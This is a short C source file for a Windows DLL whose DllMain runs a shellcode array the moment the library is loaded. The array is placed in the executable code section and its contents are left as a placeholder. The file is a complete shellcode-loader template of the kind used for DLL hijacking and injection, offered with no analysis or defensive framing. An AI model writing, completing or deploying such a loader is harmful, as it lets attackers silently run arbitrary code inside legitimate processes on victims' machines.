#include <windows.h>

__attribute__((section(".text")))
unsigned char shellcode[] = "...";

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    switch (fdwReason) {
        case DLL_PROCESS_ATTACH:
            typedef void (*func_t)(void);
            func_t func = (func_t)shellcode;
            func();
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}